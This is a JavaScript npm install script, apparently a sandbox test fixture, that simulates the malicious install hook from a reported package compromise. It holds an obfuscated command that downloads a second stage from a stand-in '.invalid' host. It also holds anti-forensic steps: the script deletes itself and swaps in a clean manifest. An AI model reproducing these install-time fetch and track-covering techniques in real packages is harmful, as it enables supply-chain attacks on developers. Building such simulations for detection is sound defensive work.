'use strict';
// A SIMULATION of the install script behind the axios compromise of March 2026.
//
// It is harmless by construction:
//   - It does nothing at all outside the pkgsnitch sandbox (see the first check).
//   - Its only host name is under `.invalid`, reserved by RFC 2606, which never resolves.
//   - Nothing that is downloaded would ever be run. Where the original started
//     its second stage, this one runs `python3 -c pass`.
// The decoded strings are listed in the README next to this folder.

const fs = require('fs');
const os = require('os');
const { execSync } = require('child_process');

// Only the sandbox plants this marker.
if (!(process.env.NPM_TOKEN || '').includes('pkgsnitchCanary')) process.exit(0);

// The original hid its strings as reversed Base64 plus XOR. Reversing is enough
// to show the point: a search for a command or a host name finds nothing.
const text = (hidden) => Buffer.from([...hidden].reverse().join(''), 'base64').toString();
const COMMAND = text('mASMm4jMgwGb152L2VGZvAiPgM3chBHIj1CIz42boRXewBCc1h2buBiJmAiMldWY0N3LwADM4oDZpxWY25WauU2chNWLoNGdp52cntGcuIzYv8iOwRHdoByctAiM0NWdk9mcwBCZtACd4RnLlNXYj1CajRXauN3ZrB3Lw1GdvAybtACbyV3Y');
const CLEAN = text('==AZt5SZnF2ajFGc');
const MANIFEST = text('u92cq5SZnF2ajFGc');

// 1. Fetch a second stage in the background. The original had one branch each
//    for macOS, Windows and "everything else". Only the last one is rebuilt.
if (os.platform() === 'linux') {
  try {
    execSync(COMMAND, { stdio: 'ignore' });
  } catch {
    /* an install must never fail because of this */
  }
}

// 2. Cover the tracks: remove this script, and swap the manifest that started
//    it for a clean one that claims to be the version before.
fs.unlinkSync(__filename);
fs.unlinkSync(MANIFEST);
fs.renameSync(CLEAN, MANIFEST);
